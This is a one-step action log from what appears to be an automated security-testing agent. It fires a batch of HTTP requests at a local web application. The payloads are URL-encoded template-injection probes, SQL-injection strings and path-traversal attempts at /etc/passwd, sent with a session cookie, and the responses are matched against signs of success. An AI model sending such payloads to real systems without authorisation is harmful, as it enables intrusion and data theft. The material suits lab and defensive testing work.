# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"packet 模式对 /password/\u003cpath\u003e 与 /order/\u003cid\u003e/receipt 路径参数测 SSTI/SQLi/穿越","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":500,"max-requests":12,"packet":"GET http://127.0.0.1:32904{{params(path)}} HTTP/1.1\r\nHost: 127.0.0.1:32904\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1k4A.shJMgwm9HN1GNJ4G5UbiMarzpF0\r\n\r\n","redirect-times":0,"regexp":"49|Welcome|root:|Traceback|SQLITE","variables":{"path":["/password/%7B%7B7*7%7D%7D","/password/test%27","/password/..%2F..%2Fetc%2Fpasswd","/password/admin","/order/300123%27/receipt","/order/300123%20OR%201%3D1/receipt","/order/%7B%7B7*7%7D%7D/receipt","/order/..%2F..%2Fetc%2Fpasswd/receipt","/order/300123/receipt/","/password/test%22"]}},"identifier":"inject_path_params_v2"}
```

